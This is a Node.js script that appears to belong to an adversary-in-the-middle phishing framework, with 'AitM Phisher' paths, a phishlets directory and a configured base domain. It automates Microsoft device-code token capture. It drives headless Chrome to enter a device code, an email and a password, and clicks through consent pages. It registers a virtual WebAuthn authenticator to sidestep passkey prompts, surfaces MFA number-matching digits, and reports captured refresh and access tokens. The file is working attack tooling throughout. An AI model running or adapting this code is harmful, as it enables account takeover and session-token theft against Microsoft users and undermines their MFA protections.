'use strict';
// Fully automated device-code capture.
//
// Requests a real code, then drives login.microsoft.com/device in a headless
// Chrome over CDP: types the code, the email and the password, and clicks
// through the FIDO-bridge / chooser / consent / Stay-signed-in pages (including
// controls inside same-site iframes). If MFA number-matching fires, it reads the
// digits off the page and prints them for the operator to approve.
//
// Env:
//   DC_USER / DC_PASS                the account (required)
//   DC_MS_CLIENT_ID / DC_MS_TENANT   optional app override
//   DC_DATA_DIR                      state dir (default .tmp/dc-browser-data)
//   DC_HTTPS_PORT / DC_HTTP_PORT     engine ports (default 9445 / 9081)
//   CHROME_PATH                      default Chrome on Windows
//   CDP_PORT                         default 9334
const { spawn } = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { Engine } = require('../src/main/engine.js');

const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.8127.38 Safari/537.36';
const PORT = Number(process.env.CDP_PORT || 9334);
const USER = process.env.DC_USER;
const PASS = process.env.DC_PASS;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Recursive same-site scan so controls inside the FIDO bridge iframe are found.
const DEEP = `window.__dc=(function(){function all(sel){var out=[];(function scan(d){try{Array.prototype.push.apply(out,d.querySelectorAll(sel));var f=d.querySelectorAll('iframe');for(var i=0;i<f.length;i++){try{if(f[i].contentDocument)scan(f[i].contentDocument);}catch(e){}}}catch(e){}})(document);return out;}return{all:all};})();`;

(async () => {
  if (!USER || !PASS) { console.error('set DC_USER / DC_PASS'); process.exit(2); }
  if (!fs.existsSync(CHROME)) { console.error('chrome not found at ' + CHROME); process.exit(2); }

  const dataDir = process.env.DC_DATA_DIR ? path.resolve(process.env.DC_DATA_DIR) : path.join(__dirname, '..', '.tmp', 'dc-browser-data');
  fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 150 });
  const engine = new Engine({
    root: path.resolve(__dirname, '..'), dataDir,
    certDir: path.join(process.env.APPDATA, 'AitM Phisher', 'certs'),
    phishletDir: path.resolve(__dirname, '..', 'phishlets'),
    baseDomain: 'bobelocks.com',
    httpsPort: Number(process.env.DC_HTTPS_PORT || 9445),
    httpPort: Number(process.env.DC_HTTP_PORT || 9081),
    openExternal: async () => {}
  });
  engine.on('log', (e) => { if (/devicecode|poll:|token:|ca:/.test(e.type || '')) console.log('[log]', e.type, String(e.message || e.detail || '').slice(0, 120)); });
  await engine.start();
  if (process.env.DC_MS_CLIENT_ID) {
    const m = { clientId: process.env.DC_MS_CLIENT_ID };
    if (process.env.DC_MS_TENANT) m.tenant = process.env.DC_MS_TENANT;
    engine.dcSaveConfig({ microsoft: m });
  }

  const r = engine.dcBegin('microsoft', {});
  const sid = r.sessionId;
  let code = null;
  for (let i = 0; i < 40 && !code; i++) {
    const s = (engine.dcDescribe().sessions || []).find((x) => x.id === sid);
    if (s && s.userCode) { code = s.userCode; console.log(`CODE ${s.userCode} -> ${s.verificationShort || s.verificationUri}`); }
    else await sleep(250);
  }
  if (!code) { console.error('no code issued'); process.exit(1); }
  const verify = (engine.dcDescribe().sessions || []).find((x) => x.id === sid).verificationUri;

  const profile = path.join(os.tmpdir(), 'dc-browser-' + Math.random().toString(36).slice(2, 9));
  const HEADLESS = process.env.DC_HEADLESS === '1';
  const args = [
    '--no-first-run', '--no-default-browser-check', '--new-window', '--window-size=1000,760',
    `--user-agent=${UA}`, `--user-data-dir=${profile}`,
    `--remote-debugging-port=${PORT}`, 'about:blank'
  ];
  if (HEADLESS) args.unshift('--headless=new');
  const chrome = spawn(CHROME, args, { stdio: 'ignore' });
  const cleanup = () => { try { chrome.kill(); } catch (e) {} try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) {} };

  let target = null;
  for (let i = 0; i < 60 && !target; i++) {
    await sleep(300);
    try { const list = await (await fetch(`http://127.0.0.1:${PORT}/json/list`)).json(); target = list.find((t) => t.type === 'page'); } catch (e) {}
  }
  if (!target) { console.error('chrome debugger never came up'); cleanup(); process.exit(1); }

  const ws = new WebSocket(target.webSocketDebuggerUrl);
  let id = 0;
  const ev = (expression) => new Promise((resolve) => {
    const myId = ++id;
    const onMsg = (e) => { const m = JSON.parse(e.data); if (m.id === myId) { ws.removeEventListener('message', onMsg); resolve(m.result && m.result.result ? m.result.result.value : undefined); } };
    ws.addEventListener('message', onMsg);
    ws.send(JSON.stringify({ id: myId, method: 'Runtime.evaluate', params: { expression, returnByValue: true, awaitPromise: true } }));
  });
  const deep = (expr) => ev(`(function(){${DEEP} return ${expr};})()`);
  const fill = (sel, val) => deep(`(function(){var e=__dc.all(${JSON.stringify(sel)})[0];if(!e)return false;e.focus();e.value=${JSON.stringify(val)};e.dispatchEvent(new Event('input',{bubbles:true}));e.dispatchEvent(new Event('change',{bubbles:true}));return true;})()`);
  const clickSel = (sel) => deep(`(function(){var e=__dc.all(${JSON.stringify(sel)})[0];if(e&&e.offsetParent!==null){e.click();return true;}return false;})()`);
  const clickText = (txt) => deep(`(function(){var q=__dc.all('button,a,[role=button],input[type=button],input[type=submit],div.tile,div.table');for(var i=0;i<q.length;i++){var t=(q[i].innerText||q[i].value||'').trim();if(t===${JSON.stringify(txt)}&&q[i].offsetParent!==null){q[i].click();return true;}}return false;})()`);
  const cmd = (method, params = {}) => new Promise((resolve) => {
    const myId = ++id;
    const onMsg = (e) => { const m = JSON.parse(e.data); if (m.id === myId) { ws.removeEventListener('message', onMsg); resolve(m.result); } };
    ws.addEventListener('message', onMsg);
    ws.send(JSON.stringify({ id: myId, method, params }));
  });
  // A real mouse click at an element's centre: element.click() is ignored by
  // some of Microsoft's tile/chooser handlers, a genuine event is not.
  const rectOf = (txt) => deep(`(function(){var q=__dc.all('button,a,[role=button],input[type=button],input[type=submit],div.tile,div[role=radio],[role=option],label');for(var i=0;i<q.length;i++){var t=(q[i].innerText||q[i].value||'').trim();if(t===${JSON.stringify(txt)}&&q[i].offsetParent!==null){var r=q[i].getBoundingClientRect();return JSON.stringify({x:r.left+r.width/2,y:r.top+r.height/2});}}return null;})()`);
  const rectClick = async (txt) => {
    const p = await rectOf(txt);
    if (!p) return false;
    const { x, y } = JSON.parse(p);
    await cmd('Input.dispatchMouseEvent', { type: 'mousePressed', x, y, button: 'left', clickCount: 1 });
    await cmd('Input.dispatchMouseEvent', { type: 'mouseReleased', x, y, button: 'left', clickCount: 1 });
    return true;
  };

  await new Promise((res) => { ws.onopen = res; });
  ws.send(JSON.stringify({ id: ++id, method: 'Page.enable' }));
  // Headless Chrome has no real platform authenticator, so the FIDO bridge can
  // hang. A virtual one makes navigator.credentials.get() settle, and the page
  // falls through to the password/Authenticator chooser.
  try {
    if (process.env.DC_VIRTUAL_AUTH !== '0') {
      await cmd('WebAuthn.enable');
      await cmd('WebAuthn.addVirtualAuthenticator', { options: { protocol: 'ctap2', transport: 'internal', hasResidentKey: false, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true } });
      console.log('webauthn: virtual authenticator registered');
    }
  } catch (e) { console.log('webauthn setup skipped:', e.message); }
  ws.send(JSON.stringify({ id: ++id, method: 'Page.navigate', params: { url: verify } }));
  await sleep(4000);

  const B = '#idSIButton9, button[type=submit], input[type=submit]';
  let filledCode = false; let filledEmail = false; let filledPass = false; let lastUrl = ''; let chooserCooldown = 0; let sentNumber = null;

  for (let i = 0; i < 160; i++) { // ~4 min
    await sleep(1500);

    const s = (engine.dcDescribe().sessions || []).find((x) => x.id === sid);
    if (s && (s.status === 'captured' || s.status === 'authorized' || s.upn)) {
      console.log('AUTHORIZED', JSON.stringify({ upn: s.upn, score: s.score, refresh: s.hasRefreshToken, mail: s.hasAccessToken }));
      try { console.log('detail', JSON.stringify(engine.dcDetail(sid)).slice(0, 300)); } catch (e) {}
      break;
    }
    if (s && s.ca) { console.log('CA_BLOCKED', JSON.stringify(s.ca)); break; }

    const snap = JSON.parse(await deep(`JSON.stringify({
      url: location.href,
      code: __dc.all('#otc, input[name=otc]').length > 0,
      email: __dc.all('#i0116, input[name=loginfmt]').length > 0,
      pass: __dc.all('#i0118, input[name=passwd]').length > 0,
      sign: (function(){var e=__dc.all('#idRichContext_DisplaySign')[0];return e?e.innerText.trim():'';})(),
      primary: __dc.all('#idSIButton9').length > 0,
      buttons: __dc.all('button,a,[role=button],input[type=button],input[type=submit],div.tile,div.table').map(function(e){return (e.innerText||e.value||'').trim();}).filter(Boolean).slice(0,16),
      body: (document.body?document.body.innerText:'').slice(0,140)
    })`));

    if (snap.sign && snap.sign !== sentNumber) {
      sentNumber = snap.sign;
      console.log(`*** MFA NUMBER: ${snap.sign}  <-- approve in Authenticator now ***`);
    }

    if (snap.code && !filledCode) { await fill('#otc, input[name=otc]', code); await sleep(400); if (await clickSel(B)) { filledCode = true; console.log('typed code'); } }
    else if (snap.email && !filledEmail) { await fill('#i0116, input[name=loginfmt]', USER); await sleep(400); if (await clickSel(B)) { filledEmail = true; console.log('typed email'); } }
    else if (snap.pass && !filledPass) { await fill('#i0118, input[name=passwd]', PASS); await sleep(400); if (await clickSel(B)) { filledPass = true; console.log('typed password'); } }
    else {
      // No text input: chooser / bridge / consent / stay-signed-in.
      if (snap.url !== lastUrl) { lastUrl = snap.url; chooserCooldown = Math.min(chooserCooldown, 4); }
      const onBridge = /\/bridge\/fido/.test(snap.url);
      // Prefer a password/Authenticator method over a passkey the headless
      // browser cannot satisfy. Real mouse click + cooldown so navigation settles
      // (element.click() was being ignored, causing a select/Next loop).
      const tile = snap.buttons.find((t) => /use my password|verification code|authenticator|code from|use a password|sign in with/i.test(t) && !/next|back|cancel|terms|privacy/i.test(t));
      const nextBtn = snap.buttons.find((t) => /^next$/i.test(t));
      if (chooserCooldown > 0) {
        chooserCooldown--;
      } else if (tile) {
        await rectClick(tile);
        await sleep(700);
        if (nextBtn) await rectClick('Next');
        chooserCooldown = 10;
        console.log(`chooser: selected "${tile}"${nextBtn ? ' + Next' : ''}`);
      } else if (!onBridge) {
        const hitPrimary = snap.primary && await clickSel('#idSIButton9');
        if (hitPrimary) { chooserCooldown = 6; console.log(`clicked: primary submit @ ${snap.url.replace(/^https:\/\/[^/]+/, '').slice(0, 34)}`); }
        else {
          const acts = [...new Set(snap.buttons.filter((t) => /^(yes|continue|next|sign in|accept|approve|ok)$/i.test(t)))];
          for (const a of acts) await rectClick(a);
          if (acts.length) { chooserCooldown = 6; console.log(`clicked: ${acts.join(', ')} @ ${snap.url.replace(/^https:\/\/[^/]+/, '').slice(0, 30)}`); }
          else if (i % 6 === 0) console.log(`[${i}] ${snap.url.replace(/^https:\/\/[^/]+/, '').slice(0, 40)} btns=${JSON.stringify(snap.buttons.slice(0, 8))}`);
        }
      } else if (onBridge && i % 6 === 0) {
        console.log(`[${i}] bridge/fido (waiting)`);
      }
    }
  }

  ws.close();
  cleanup();
  await engine.stop();
  process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
